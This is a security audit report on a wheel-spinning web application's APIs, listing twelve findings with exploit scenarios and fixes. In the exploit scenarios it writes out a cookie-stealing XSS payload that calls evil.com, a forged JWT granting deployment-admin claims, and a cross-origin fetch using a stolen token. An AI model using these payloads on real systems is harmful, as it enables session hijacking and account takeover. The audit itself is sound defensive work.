# Security Audit: Query Parameter & HTTP Request Vulnerabilities

**Date:** 2026-02-27
**Scope:** All backend services, web UI, routing/auth/middleware, CloudFormation, and deployment scripts
**Exclusions:** Desktop/Electron/Windows code, path traversal class

---

## Executive Summary

- **CRITICAL: DynamoDB Scan Injection** — The v1 `GET /wheel` endpoint passes query string parameters directly to `Wheel.scan(**parameters)`, allowing arbitrary DynamoDB expression injection.
- **CRITICAL: JWT Signature Bypass** — Both the API Gateway authorizer and wheel group middleware decode JWT tokens without cryptographic signature verification, allowing token forgery.
- **CRITICAL: Wildcard CORS on Authenticated Endpoints** — Every API response includes `Access-Control-Allow-Origin: *`, enabling cross-origin credential theft via Bearer tokens.
- **HIGH: Stored XSS / Open Redirect via Participant URLs** — User-supplied `participant_url` values are rendered directly in `<a href>` and `window.open()` without protocol validation, allowing `javascript:` injection.
- **HIGH: Full Stack Trace Disclosure** — The v1 API returns `traceback.format_exc()` in 500 error responses, leaking internal code paths and dependencies.
- **HIGH: Authentication Bypass via Substring Matching** — The public endpoint check uses `'/config' in path`, allowing crafted paths to bypass authentication.
- **HIGH: Wildcard API Gateway IAM Policy** — All authenticated users receive `/*/*` policy allowing access to all API methods regardless of role.
- **MEDIUM: Missing Cache-Control and Vary Headers** — No `Cache-Control: private, no-store` or `Vary: Authorization` headers, risking cross-user cache data leakage via CloudFront.
- **MEDIUM: Type Confusion in `bool()` Conversion** — `bool("false")` evaluates to `True` in Python, causing the rigging `hidden` flag to behave contrary to user intent.
- **MEDIUM: Temporary Passwords Returned in API Responses** — The `create_wheel_group_user` endpoint returns plaintext temporary passwords in HTTP response bodies.

---

## Endpoint & Parameter Inventory

### V1 API Endpoints (api/)

| Endpoint | Method | Auth | Parameters | Handler File:Line |
|---|---|---|---|---|
| `/config` | GET | No | None | `api/base.py:106` |
| `/wheel` | GET | Yes | **queryStringParameters (ALL)** | `api/wheel.py:118-146` |
| `/wheel` | PUT,POST | Yes | body: `name` | `api/wheel.py:20-59` |
| `/wheel/{wheel_id}` | GET | Yes | path: `wheel_id` | `api/wheel.py:91-115` |
| `/wheel/{wheel_id}` | DELETE | Yes | path: `wheel_id` | `api/wheel.py:62-89` |
| `/wheel/{wheel_id}` | PUT,POST | Yes | path: `wheel_id`, body: `name` | `api/wheel.py:149-190` |
| `/wheel/{wheel_id}/reset` | PUT,POST | Yes | path: `wheel_id` | `api/wheel.py:193-210` |
| `/wheel/{wheel_id}/unrig` | PUT,POST | Yes | path: `wheel_id` | `api/wheel.py:213-230` |
| `/wheel/{wheel_id}/participant` | GET | Yes | path: `wheel_id` | `api/wheel_participant.py:98-124` |
| `/wheel/{wheel_id}/participant` | PUT,POST | Yes | path: `wheel_id`, body: `name`, `url` | `api/wheel_participant.py:20-69` |
| `/wheel/{wheel_id}/participant/{participant_id}` | DELETE | Yes | path: both IDs | `api/wheel_participant.py:72-95` |
| `/wheel/{wheel_id}/participant/{participant_id}` | PUT,POST | Yes | path: both IDs, body: `name`, `url` | `api/wheel_participant.py:127-177` |
| `/wheel/{wheel_id}/participant/{participant_id}/select` | PUT,POST | Yes | path: both IDs | `api/wheel_participant.py:180-203` |
| `/wheel/{wheel_id}/participant/{participant_id}/rig` | PUT,POST | Yes | path: both IDs, body: `hidden` | `api/wheel_participant.py:206-231` |
| `/wheel/{wheel_id}/participant/suggest` | GET | Yes | path: `wheel_id` | `api/wheel_participant.py:234-266` |

### V2 API Endpoints (api-v2/)

| Endpoint | Method | Auth | Parameters | Handler File:Line |
|---|---|---|---|---|
| `/v2/config` | GET | No | None | `api-v2/wheel_group_management.py:648` |
| `/v2/wheel-group/create-public` | POST | **No** | body: `wheel_group_name`, `admin_user.*` | `api-v2/wheel_group_management.py:901` |
| `/v2/wheel-group` | GET | Yes | None (context) | `api-v2/wheel_group_management.py:310` |
| `/v2/wheel-group` | POST | Yes | body: `wheel_group_name` | `api-v2/wheel_group_management.py:222` |
| `/v2/wheel-group` | PUT | Yes | body: `wheel_group_name`, `settings`, `quotas` | `api-v2/wheel_group_management.py:350` |
| `/v2/wheel-group/delete-recursive` | DELETE | Yes | None (context) | `api-v2/wheel_group_management.py:1036` |
| `/v2/wheel-group/users` | GET | Yes | None (context) | `api-v2/wheel_group_management.py:425` |
| `/v2/wheel-group/users` | POST | Yes | body: `email`, `username`, `role` | `api-v2/wheel_group_management.py:459` |
| `/v2/wheel-group/users/{user_id}` | DELETE | Yes | path: `user_id` | `api-v2/wheel_group_management.py:827` |
| `/v2/wheel-group/users/{user_id}/role` | PUT | Yes | path: `user_id`, body: `role` | `api-v2/wheel_group_management.py:583` |
| `/v2/wheels` | GET | Yes | None (context) | `api-v2/wheel_operations.py:144` |
| `/v2/wheels` | POST | Yes | body: `wheel_name`, `description`, `settings` | `api-v2/wheel_operations.py:165` |
| `/v2/wheels/{wheel_id}` | GET | Yes | path: `wheel_id` | `api-v2/wheel_operations.py:216` |
| `/v2/wheels/{wheel_id}` | PUT | Yes | path: `wheel_id`, body: `wheel_name`, `description`, `settings` | `api-v2/wheel_operations.py:247` |
| `/v2/wheels/{wheel_id}` | DELETE | Yes | path: `wheel_id` | `api-v2/wheel_operations.py:310` |
| `/v2/wheels/{wheel_id}/reset` | POST | Yes | path: `wheel_id`, body: `reason` | `api-v2/wheel_operations.py:333` |
| `/v2/wheels/{wheel_id}/participants` | GET | Yes | path: `wheel_id` | `api-v2/participant_operations.py:159` |
| `/v2/wheels/{wheel_id}/participants` | POST | Yes | path: `wheel_id`, body: `participant_name`, `participant_url`, `weight` | `api-v2/participant_operations.py:188` |
| `/v2/wheels/{wheel_id}/participants/{participant_id}` | GET | Yes | path: both IDs | `api-v2/participant_operations.py:256` |
| `/v2/wheels/{wheel_id}/participants/{participant_id}` | PUT | Yes | path: both IDs, body: `participant_name`, `participant_url`, `weight` | `api-v2/participant_operations.py:286` |
| `/v2/wheels/{wheel_id}/participants/{participant_id}` | DELETE | Yes | path: both IDs | `api-v2/participant_operations.py:364` |
| `/v2/wheels/{wheel_id}/participants/{participant_id}/rig` | POST | Yes | path: both IDs, body: `reason`, `hidden` | `api-v2/participant_operations.py:420` |
| `/v2/wheels/{wheel_id}/participants/{participant_id}/select` | POST | Yes | path: both IDs | `api-v2/participant_operations.py:492` |
| `/v2/wheels/{wheel_id}/unrig` | DELETE | Yes | path: `wheel_id` | `api-v2/participant_operations.py:600` |
| `/v2/wheels/{wheel_id}/suggest` | POST | Yes | path: `wheel_id`, body: `apply_changes` | `api-v2/selection_algorithms.py:161` |
| `/v2/wheels/{wheel_id}/probabilities` | GET | Yes | path: `wheel_id` | `api-v2/selection_algorithms.py:273` |
| `/v2/admin/wheel-groups` | GET | Deploy Admin | None | `api-v2/deployment_admin_operations.py:200` |
| `/v2/admin/wheel-groups/{wheel_group_id}` | DELETE | Deploy Admin | path: `wheel_group_id` | `api-v2/deployment_admin_operations.py:253` |
| `/auth/me` | GET | Yes | None | `api-v2/wheel_group_management.py:697` |

---

## Findings

### Finding 1: DynamoDB Scan Injection via Query String Parameters

**Severity:** CRITICAL
**Rationale:** Arbitrary DynamoDB operation parameters can be injected, enabling data exfiltration, denial of service, and authorization bypass.

**Affected endpoint(s):** `GET /wheel` (v1 API)
**Parameter(s):** Any query string parameter

**Source -> Sink chain:**
```
HTTP GET /wheel?FilterExpression=...&ExpressionAttributeValues=...
  -> event['queryStringParameters']
  -> api/wheel.py:145: parameters = event.get('queryStringParameters', None) or {}
  -> api/wheel.py:146: Wheel.scan(**parameters)
  -> boto3 DynamoDB Table.scan() with attacker-controlled kwargs
```

**Evidence:** `api/wheel.py:145-146`
```python
parameters = event.get('queryStringParameters', None) or {}
return Wheel.scan(**parameters)
```

**Exploit scenario:**
An attacker sends `GET /wheel?ProjectionExpression=id,name&Limit=1000` to control what data is returned and how much. More dangerously, `GET /wheel?FilterExpression=attribute_exists(rigging)` could expose which wheels are rigged. The attacker can inject `Select`, `ExclusiveStartKey`, `ConsistentRead`, or any other DynamoDB scan parameter.

**Impact:** Data exfiltration of all wheel records, enumeration of internal attributes (like `rigging`), resource exhaustion via expensive full-table scans without pagination limits.

**Fix recommendation:** Remove query parameter pass-through. Implement explicit parameter allowlisting:
```python
def list_wheels(event):
    # Do not pass user input to scan()
    return Wheel.scan()
```

**Not path traversal because:** This is a NoSQL injection via DynamoDB operation parameter injection, not filesystem path control.

**Not a repeat because:** Unique finding — only instance of `scan(**parameters)` with user input in the codebase.

---

### Finding 2: JWT Token Validation Without Signature Verification

**Severity:** CRITICAL
**Rationale:** Any actor who can craft a JWT with valid-looking claims can bypass authentication entirely. No cryptographic verification means token forgery is trivial.

**Affected endpoint(s):** All authenticated endpoints (both v1 and v2 APIs)
**Parameter(s):** `Authorization` header (Bearer token)

**Source -> Sink chain:**
```
Authorization: Bearer <forged-jwt>
  -> api-v2/api_gateway_authorizer.py:148: token extraction
  -> api-v2/api_gateway_authorizer.py:155: decode_jwt_payload_only(jwt_token)
  -> api-v2/api_gateway_authorizer.py:15-34: base64 decode only, NO signature check
  -> api-v2/api_gateway_authorizer.py:200: generate_policy() with forged claims
  -> IAM Allow policy returned to API Gateway
```

**Evidence:** `api-v2/api_gateway_authorizer.py:15-34`
```python
def decode_jwt_payload_only(token: str) -> dict:
    """Decode JWT payload without signature verification (inline copy)"""
    import base64
    try:
        parts = token.split('.')
        if len(parts) != 3:
            raise ValueError("Invalid JWT format")
        payload_encoded = parts[1]
        payload_encoded += '=' * (4 - len(payload_encoded) % 4)
        payload_bytes = base64.urlsafe_b64decode(payload_encoded)
        payload = json.loads(payload_bytes.decode('utf-8'))
        return payload
    except Exception as e:
        raise ValueError(f"Failed to decode JWT payload: {str(e)}")
```

Identical code in `api-v2/wheel_group_middleware.py:18-37`.

**Exploit scenario:** An attacker crafts a JWT with `{"sub":"attacker","email":"admin@target.com","custom:deployment_admin":"true","exp":9999999999,"iss":"https://cognito-idp.us-west-2.amazonaws.com/pool","aud":"client-id","token_use":"id"}`, base64-encodes it with an arbitrary header and signature. The authorizer accepts it because it never validates the signature against Cognito's JWKS endpoint.

**Impact:** Complete authentication bypass, privilege escalation to deployment admin, access to all wheel groups and user data.

**Fix recommendation:** Use PyJWT library with RS256 algorithm and Cognito's JWKS endpoint for signature validation:
```python
import jwt, requests
jwks_url = f"https://cognito-idp.{region}.amazonaws.com/{user_pool_id}/.well-known/jwks.json"
jwks = requests.get(jwks_url).json()
payload = jwt.decode(token, jwks, algorithms=['RS256'], audience=client_id)
```

**Not path traversal because:** This is an authentication bypass via cryptographic failure, not filesystem path control.

**Not a repeat because:** Root cause is absence of JWT signature verification — distinct from all other findings.

---

### Finding 3: Authentication Bypass via Overly Broad Public Endpoint Matching

**Severity:** HIGH
**Rationale:** Substring matching allows crafted paths to bypass authentication middleware entirely.

**Affected endpoint(s):** Any endpoint whose path can be crafted to contain `/config` or `create-public` as a substring.
**Parameter(s):** URL path (request path)

**Source -> Sink chain:**
```
GET /v2/wheels?foo=/config  (or path manipulation)
  -> index.py:117: request_path = path_info or resource_path
  -> index.py:134: is_public_endpoint(request_path)
  -> index.py:143: '/config' in path_without_stage  (SUBSTRING MATCH)
  -> Returns True -> authentication SKIPPED
```

**Evidence:** `index.py:141-150`
```python
public_checks = [
    '/config' in path_without_stage,            # Matches ANY path containing '/config'
    '/wheel-group/create-public' in path_without_stage,
    'create-public' in path_without_stage,       # Matches ANY path containing 'create-public'
    path_without_stage.endswith('/config'),
    path_without_stage.endswith('/create-public')
]
return any(public_checks)
```

**Exploit scenario:** If API Gateway passes a path like `/v2/wheels/config-test` or an attacker can influence the `path` field in the Lambda event, the substring check `'/config' in path` would match, causing the authentication middleware to be skipped entirely. While API Gateway routing may limit exploitability, the check is defense-in-depth failure — if any route contains "config" as a substring (e.g., a future `/wheel-settings/reconfig` endpoint), it would be publicly accessible.

**Impact:** Authentication bypass on endpoints whose paths happen to contain these substrings.

**Fix recommendation:** Use exact prefix/path matching instead of substring matching:
```python
PUBLIC_PATHS = {'/v2/config', '/app/api/v2/config', '/v2/wheel-group/create-public', '/app/api/v2/wheel-group/create-public'}
return path_without_stage in PUBLIC_PATHS
```

**Not path traversal because:** This is an authentication bypass via incorrect path matching logic, not filesystem path control.

**Not a repeat because:** Distinct from JWT bypass — this is a routing-level auth skip, not a token validation failure.

---

### Finding 4: Stored XSS / Open Redirect via Participant URL

**Severity:** HIGH
**Rationale:** User-controlled URLs stored in the database are rendered directly in `<a href>` and `window.open()` without protocol validation, enabling JavaScript execution.

**Affected endpoint(s):**
- `POST /wheel/{wheel_id}/participant` (stores the URL)
- `PUT /wheel/{wheel_id}/participant/{participant_id}` (updates the URL)
- Wheel UI page (renders the URL)
**Parameter(s):** body: `url` (v1), `participant_url` (v2)

**Source -> Sink chain:**
```
POST /v2/wheels/{id}/participants  body: {"participant_url": "javascript:alert(document.cookie)"}
  -> Stored in DynamoDB (no protocol validation on backend)
  -> GET /v2/wheels/{id}/participants  (returns URL in response)
  -> ui-v2/src/components/participant_table/participant_row.jsx:84:
     <LinkWrapper to={participant.participant_url} remote={true}>
  -> ui-v2/src/util.jsx:184: <a href={to} {...anchorProps}>  (SINK)

  -> ui-v2/src/components/wheel.jsx:517:
     window.open(this.state.selectedParticipant.participant_url)  (SINK)
```

**Evidence:** `ui-v2/src/components/wheel.jsx:517`
```javascript
window.open(this.state.selectedParticipant.participant_url);
```

`ui-v2/src/util.jsx:181-184`
```javascript
if (isRemote) {
    const {to, ...anchorProps} = props;
    link = <a href={to} {...anchorProps}>{props.children}</a>;
}
```

`ui/src/components/wheel.jsx:327` (v1 UI has the same issue)
```javascript
window.open(this.state.selectedParticipant.url);
```

**Exploit scenario:** An authenticated user with participant management permissions creates a participant with `participant_url` set to `javascript:alert(document.cookie)`. When any user views the wheel and the participant is selected (either via spin or clicking in the table), `window.open()` executes the JavaScript payload. Alternatively, `data:text/html,<script>fetch('https://evil.com/steal?c='+document.cookie)</script>` could exfiltrate session tokens.

**Impact:** Session hijacking, credential theft, phishing via open redirect to attacker-controlled domains.

**Fix recommendation:** Validate URL protocol on both backend and frontend:
```python
# Backend validation (participant_operations.py)
from urllib.parse import urlparse
def validate_participant_url(url):
    if url:
        parsed = urlparse(url)
        if parsed.scheme not in ('http', 'https', ''):
            raise BadRequestError("URL must use http or https protocol")
```
```javascript
// Frontend validation
const isSafeUrl = (url) => {
  try { return ['http:', 'https:'].includes(new URL(url).protocol); }
  catch { return false; }
};
```

**Not path traversal because:** This is a stored XSS/open redirect via unsafe URL handling in `href`/`window.open()`, not filesystem path control.

**Not a repeat because:** Unique stored XSS vector via participant URLs — distinct from all other findings.

---

### Finding 5: Full Stack Trace Disclosure in Error Responses

**Severity:** HIGH
**Rationale:** Internal Python stack traces returned to clients expose file paths, library versions, database table names, and code structure.

**Affected endpoint(s):** All v1 API endpoints (via `@route` decorator)
**Parameter(s):** Any request that triggers an unhandled exception

**Source -> Sink chain:**
```
Any v1 API request causing exception
  -> api/base.py:89: func(event) raises Exception
  -> api/base.py:95-99: except Exception handler
  -> api/base.py:97: body=f"Internal Service Exception: {traceback.format_exc()}"
  -> HTTP 500 response body contains full stack trace
```

**Evidence:** `api/base.py:95-99`
```python
except Exception:
    return Response(
        body=f"Internal Service Exception: {traceback.format_exc()}",
        status_code=500
    ).to_response()
```

Additionally, v2 API exposes `str(e)` in error responses across all handlers:
- `index.py:470`: `{'error': f'Internal server error: {str(e)}'}`
- `api-v2/wheel_group_management.py:346,421,455,579,644,897`: `f'Internal server error: {str(e)}'`
- `api-v2/wheel_group_middleware.py:245`: `f'Authentication failed: {str(e)}'`

**Exploit scenario:** An attacker sends a malformed request to trigger an exception. The stack trace reveals internal paths (`/opt/python/api-v2/...`), DynamoDB table names, boto3 error details, and code flow. This information aids further targeted attacks.

**Impact:** Information disclosure enabling reconnaissance — attacker learns internal architecture, dependencies, table names, and code paths.

**Fix recommendation:** Return generic error messages. Log details server-side only:
```python
except Exception as e:
    logger.error(f"Internal error: {traceback.format_exc()}")
    return Response(body="Internal server error", status_code=500).to_response()
```

**Not path traversal because:** This is information disclosure via unmasked exception details, not filesystem path control.

**Not a repeat because:** Distinct root cause — error handler design returning raw tracebacks. Different from all other findings.

---

### Finding 6: Wildcard CORS on Authenticated Endpoints

**Severity:** HIGH
**Rationale:** `Access-Control-Allow-Origin: *` on endpoints that accept `Authorization` headers allows any website to read authenticated API responses via cross-origin requests.

**Affected endpoint(s):** All API endpoints (both v1 and v2)
**Parameter(s):** N/A (infrastructure configuration)

**Source -> Sink chain:**
```
Attacker's website makes fetch() with user's Bearer token
  -> API Gateway returns response with Access-Control-Allow-Origin: *
  -> Browser allows cross-origin response reading
  -> Attacker's JavaScript reads wheel group data, user lists, etc.
```

**Evidence:** `index.py:59-61`
```python
DEFAULT_HEADERS = {
    'Content-Type': 'application/json',
    'Access-Control-Allow-Origin': '*',
```

`api-v2/wheel_group_management.py:78-80`
```python
CORS_HEADERS = {
    'Content-Type': 'application/json',
    'Access-Control-Allow-Origin': '*'
}
```

Same pattern in `api-v2/participant_operations.py:25-27`, `api-v2/wheel_operations.py:24-26`, `api-v2/selection_algorithms.py:24-26`, `api-v2/deployment_admin_operations.py:50-52`.

Also in CloudFormation: `cloudformation-v2/api-gateway-v2.yml` lines 112, 149, 181, 231, 266, 294, 874, 884, 894, 904 (all OPTIONS and Gateway Response configs use `'*'`).

**Exploit scenario:** An attacker creates a page at `https://evil.com` that makes `fetch('https://api.target.com/v2/wheels', {headers: {'Authorization': 'Bearer ' + stolen_token}})`. Because the API returns `Access-Control-Allow-Origin: *`, the browser allows the attacker's JavaScript to read the response containing wheel and participant data.

Note: While `*` with Bearer tokens in headers (not cookies) has limited browser auto-attach risk, if the attacker obtains a token via any other vector (XSS, log leakage, etc.), wildcard CORS allows full API access from any origin.

**Impact:** Cross-origin data theft when combined with any token leakage vector.

**Fix recommendation:** Restrict CORS to the application's actual frontend domain:
```python
ALLOWED_ORIGIN = os.environ.get('FRONTEND_ORIGIN', 'https://your-cloudfront-domain.com')
CORS_HEADERS = {
    'Access-Control-Allow-Origin': ALLOWED_ORIGIN,
    'Vary': 'Origin'
}
```

**Not path traversal because:** This is a CORS misconfiguration enabling cross-origin attacks, not filesystem path control.

**Not a repeat because:** Distinct infrastructure-level misconfiguration — different from all code-level vulnerabilities.

---

### Finding 7: Wildcard IAM Policy Grants All Authenticated Users Full API Access

**Severity:** HIGH
**Rationale:** The API Gateway authorizer returns a `/*/*` wildcard resource policy for ALL authenticated users, regardless of role, meaning role-based access control exists only in downstream Lambda handlers.

**Affected endpoint(s):** All authenticated endpoints via API Gateway authorizer
**Parameter(s):** `Authorization` header

**Source -> Sink chain:**
```
Any authenticated request
  -> api-v2/api_gateway_authorizer.py:200: generate_policy(email, 'Allow', methodArn, context)
  -> api-v2/api_gateway_authorizer.py:226-229: wildcard_resource = '.../dev/*/*'
  -> API Gateway caches policy for ~5 minutes
  -> User can invoke ANY method/path during cache period
```

**Evidence:** `api-v2/api_gateway_authorizer.py:226-231`
```python
resource_parts = resource.split('/')
if len(resource_parts) >= 3:
    # Keep API Gateway ID and stage, but use wildcard for method and path
    wildcard_resource = '/'.join(resource_parts[:2]) + '/*/*'
else:
    wildcard_resource = resource
```

**Exploit scenario:** A user with `USER` role (only `spin_wheel`, `view_wheels` permissions) authenticates. The authorizer returns an Allow policy for `/*/*`. API Gateway caches this policy. The user can now call admin endpoints like `DELETE /v2/admin/wheel-groups/{id}` — although the downstream Lambda checks permissions, the API Gateway layer provides no defense in depth. If any downstream handler has a missing permission check, the user has unrestricted access.

**Impact:** Reduced defense-in-depth. If any endpoint handler omits a permission check, all authenticated users can access it. API Gateway's caching of wildcard policies amplifies the risk.

**Fix recommendation:** Generate resource-specific policies based on role:
```python
if role == 'USER':
    resources = [f"{base}/GET/v2/wheels*", f"{base}/POST/v2/wheels/*/suggest"]
elif role == 'ADMIN':
    resources = [f"{base}/*/*"]
```

**Not path traversal because:** This is an authorization policy misconfiguration, not filesystem path control.

**Not a repeat because:** Distinct from JWT bypass (Finding 2) — this is about overly broad policies AFTER successful authentication.

---

### Finding 8: Deployment Admin Privilege Escalation via Forged JWT Claim

**Severity:** HIGH
**Rationale:** The `custom:deployment_admin` JWT claim is trusted without database validation, and combined with Finding 2 (no signature verification), allows any user to escalate to deployment admin.

**Affected endpoint(s):** All endpoints (deployment admin bypasses all permission checks)
**Parameter(s):** JWT claim `custom:deployment_admin`

**Source -> Sink chain:**
```
Forged JWT with custom:deployment_admin = "true"
  -> api-v2/api_gateway_authorizer.py:173: is_deployment_admin = payload.get('custom:deployment_admin') == 'true'
  -> api-v2/api_gateway_authorizer.py:175-193: Creates admin context WITHOUT database lookup
  -> Full admin permissions granted: view_all_wheel_groups, delete_wheel_group, manage_deployment, etc.
```

**Evidence:** `api-v2/api_gateway_authorizer.py:172-193`
```python
is_deployment_admin = payload.get('custom:deployment_admin') == 'true'

if is_deployment_admin:
    # For deployment admin, create context without database lookup
    wheel_group_info = {
        'user_id': payload.get('sub'),
        'role': 'DEPLOYMENT_ADMIN',
        'deployment_admin': True,
        'permissions': [
            'view_all_wheel_groups', 'delete_wheel_group', 'manage_deployment',
            'create_wheel', 'delete_wheel', 'manage_participants', 'spin_wheel',
            'view_wheels', 'manage_users', 'manage_wheel_group', 'rig_wheel'
        ]
    }
```

Same pattern in `api-v2/wheel_group_middleware.py:179-192` and `api-v2/deployment_admin_operations.py:89-93`.

**Exploit scenario:** Combined with Finding 2, an attacker forges a JWT with `custom:deployment_admin: "true"`. The authorizer grants deployment admin access without any database lookup. The attacker can then list all wheel groups (`GET /v2/admin/wheel-groups`), delete any wheel group (`DELETE /v2/admin/wheel-groups/{id}`), and access all tenant data.

**Impact:** Complete cross-tenant data access and destruction. Full administrative control over the entire deployment.

**Fix recommendation:** Always validate deployment admin status against a database or Cognito group membership, never trust JWT claims alone:
```python
if is_deployment_admin:
    # Verify against database
    admin_record = AdminRepository.get_admin(payload.get('sub'))
    if not admin_record or not admin_record.get('is_deployment_admin'):
        raise Exception('Unauthorized')
```

**Not path traversal because:** This is a privilege escalation via unvalidated JWT claims, not filesystem path control.

**Not a repeat because:** While related to Finding 2 (JWT bypass), this is a distinct authorization logic flaw — even with proper JWT signatures, trusting custom claims without DB validation is vulnerable.

---

### Finding 9: Missing Cache-Control and Vary Headers

**Severity:** MEDIUM
**Rationale:** CloudFront may cache authenticated API responses and serve them to different users if cache keys don't properly differentiate by authorization.

**Affected endpoint(s):** All API endpoints served through CloudFront
**Parameter(s):** N/A (missing response headers)

**Source -> Sink chain:**
```
User A: GET /v2/wheels (with Authorization: Bearer token-A)
  -> CloudFront forwards, caches response (no Cache-Control, no Vary)
User B: GET /v2/wheels (with Authorization: Bearer token-B)
  -> CloudFront MAY serve User A's cached response
```

**Evidence:** All response header definitions lack `Cache-Control` and `Vary`:

`api-v2/wheel_group_management.py:78-81`:
```python
CORS_HEADERS = {
    'Content-Type': 'application/json',
    'Access-Control-Allow-Origin': '*'
}
# Missing: 'Cache-Control': 'private, no-cache, no-store', 'Vary': 'Authorization'
```

CloudFront config (`cloudformation-v2/frontend-v2.yml:92-105`) forwards `Authorization` header and sets `DefaultTTL: 0`, but the origin responses don't include explicit cache directives. If CloudFront behavior changes or edge caches behave differently, data leakage could occur.

**Impact:** Potential cross-user data leakage through CloudFront caching.

**Fix recommendation:** Add `Cache-Control` and `Vary` headers to all authenticated responses:
```python
CORS_HEADERS = {
    'Content-Type': 'application/json',
    'Access-Control-Allow-Origin': ALLOWED_ORIGIN,
    'Cache-Control': 'private, no-cache, no-store, must-revalidate',
    'Vary': 'Authorization, Origin'
}
```

**Not path traversal because:** This is a cache misconfiguration, not filesystem path control.

**Not a repeat because:** Distinct from CORS (Finding 6) — this is about cache behavior, not cross-origin policies.

---

### Finding 10: Type Confusion in Boolean Conversion

**Severity:** MEDIUM
**Rationale:** `bool("false")` evaluates to `True` in Python, causing the rigging `hidden` flag to always be `True` when any string value is provided.

**Affected endpoint(s):** `PUT/POST /wheel/{wheel_id}/participant/{participant_id}/rig` (v1 API)
**Parameter(s):** body: `hidden`

**Source -> Sink chain:**
```
POST /wheel/{id}/participant/{pid}/rig  body: {"hidden": "false"}
  -> api/wheel_participant.py:229: hidden = bool(event['body'].get('hidden', False))
  -> bool("false") == True
  -> Rigging stored with hidden=True (OPPOSITE of user intent)
  -> Rigged selection is hidden from UI, but rigging still active
```

**Evidence:** `api/wheel_participant.py:229`
```python
hidden = bool(event['body'].get('hidden', False))
```

**Exploit scenario:** An administrator rigs a wheel and explicitly sets `"hidden": "false"` intending the rigging to be visible. Python's `bool("false")` returns `True`, so the rigging becomes hidden. This could be used to conceal rigging that was intended to be transparent.

**Impact:** Rigging visibility behaves contrary to user intent, potentially concealing manipulation.

**Fix recommendation:**
```python
hidden_value = event['body'].get('hidden', False)
hidden = hidden_value is True or hidden_value == 'true'
```

**Not path traversal because:** This is type confusion in boolean conversion, not filesystem path control.

**Not a repeat because:** Unique type coercion bug — distinct from all other findings.

---

### Finding 11: Temporary Password Returned in API Response

**Severity:** MEDIUM
**Rationale:** Plaintext temporary passwords are included in HTTP response bodies, potentially logged by proxies, CDNs, or monitoring tools.

**Affected endpoint(s):** `POST /v2/wheel-group/users`
**Parameter(s):** Response body

**Evidence:** `api-v2/wheel_group_management.py:551`
```python
created_user['temporary_password'] = temp_password  # Use generated password
created_user['password_reset_required'] = True
```

**Exploit scenario:** An admin creates a new user. The API response containing the temporary password traverses CloudFront, any API monitoring/logging tools, and the browser's network tab. If any of these log response bodies, the password is exposed.

**Impact:** Credential exposure through response body logging.

**Fix recommendation:** Return the password through a more secure channel, or at minimum, set `Cache-Control: no-store` on this specific response and avoid logging response bodies.

**Not path traversal because:** This is credential exposure in API responses, not filesystem path control.

**Not a repeat because:** Unique credential handling issue — distinct from all other findings.

---

### Finding 12: Public Unauthenticated Wheel Group Creation

**Severity:** MEDIUM
**Rationale:** The `create-public` endpoint allows anyone on the internet to create wheel groups and admin accounts without rate limiting.

**Affected endpoint(s):** `POST /v2/wheel-group/create-public`
**Parameter(s):** body: `wheel_group_name`, `admin_user.username`, `admin_user.email`, `admin_user.password`

**Evidence:** `api-v2/wheel_group_management.py:901-902`
```python
@handle_api_exceptions
def create_wheel_group_public(event, context=None):
    """Create a new wheel group (public registration without authentication)"""
```

CloudFormation confirms no auth: `cloudformation-v2/api-gateway-v2.yml:127-134`:
```yaml
WheelGroupCreatePublicPostMethod:
  Properties:
    AuthorizationType: NONE
```

**Exploit scenario:** An attacker scripts rapid creation of thousands of wheel groups and Cognito users, exhausting DynamoDB capacity, Cognito user pool limits, and incurring AWS costs.

**Impact:** Resource exhaustion, cost amplification, potential denial of service.

**Fix recommendation:** Add rate limiting (API Gateway throttling, WAF rate rules), CAPTCHA, or require an invitation code.

**Not path traversal because:** This is an abuse of an unauthenticated endpoint, not filesystem path control.

**Not a repeat because:** Distinct from auth bypass findings — this endpoint is intentionally public but lacks abuse controls.

---

## Edge-Case Coverage Notes

### Parameter Pollution
- **Checked:** `queryStringParameters` vs `multiValueQueryStringParameters` handling. API Gateway sends single-value parameters in `queryStringParameters`; the v1 `list_wheels` endpoint passes these directly to `scan()` (Finding 1).
- **V2 API:** Does not read `queryStringParameters` at all — uses only path parameters and request body. No parameter pollution risk in v2.

### Multi-Encoding / Unicode Normalization
- **Checked:** API Gateway handles URL decoding before passing to Lambda. No double-decoding or unicode normalization issues found in application code. Path parameters are used as opaque DynamoDB keys (UUIDs).

### Type Confusion
- **Checked:** `bool()` type confusion in `wheel_participant.py:229` (Finding 10). `float()` conversion in `participant_operations.py:116-124` is properly validated with bounds checking. `json.loads()` body parsing silently defaults to `{}` on failure (`index.py:107-109`) — safe but masks malformed input.

### URL Parsing Quirks
- **Checked:** No URL parsing on backend for SSRF or redirect purposes. Participant URLs are stored as-is without parsing. Frontend renders them directly (Finding 4).

### Proxy/CDN Quirks
- **Checked:** CloudFront forwards `Authorization` header with `DefaultTTL: 0` but lacks `Vary: Authorization` in responses (Finding 9). Stage prefix stripping in `index.py:138-139` is safe (`/dev/`, `/prod/`, `/staging/`).

### Inconsistent Validation
- **Checked:** V1 API performs minimal validation (name non-empty). V2 API performs comprehensive validation (length limits, type checks, duplicate detection). The coexistence of v1 and v2 means v1's weaker validation is exploitable.

---

## Appendix: Complete Query-Parameter/Event-Field Reads with File+Line

### Query String Parameter Reads
| File | Line | Code | Risk |
|---|---|---|---|
| `api/wheel.py` | 145 | `event.get('queryStringParameters', None) or {}` | **CRITICAL** — passed to `scan()` |

### Path Parameter Reads
| File | Line | Code |
|---|---|---|
| `api/wheel.py` | 76, 115, 178, 208, 228 | `event['pathParameters']['wheel_id']` |
| `api/wheel_participant.py` | 51, 87-88, 121, 160-161, 196-197, 227-228, 255 | `event['pathParameters']['wheel_id']` / `['participant_id']` |
| `api-v2/wheel_operations.py` | 225, 265, 319, 346 | `event.get('pathParameters', {}).get('wheel_id')` |
| `api-v2/participant_operations.py` | 168, 203, 265-266, 301-302, 373-374, 434-435, 501-502, 609 | `event.get('pathParameters', {}).get('wheel_id')` / `('participant_id')` |
| `api-v2/selection_algorithms.py` | 177, 282 | `event.get('pathParameters', {}).get('wheel_id')` |
| `api-v2/wheel_group_management.py` | 596, 836 | `event.get('pathParameters', {}).get('user_id')` |
| `api-v2/deployment_admin_operations.py` | 271 | `event.get('pathParameters', {}).get('wheel_group_id')` |

### Request Body Reads
| File | Line | Field | Validation |
|---|---|---|---|
| `api/wheel.py` | 45-46 | `body.get('name')` | Non-empty string |
| `api/wheel_participant.py` | 52-53 | `body.get('name')`, `body.get('url')` | Non-empty string |
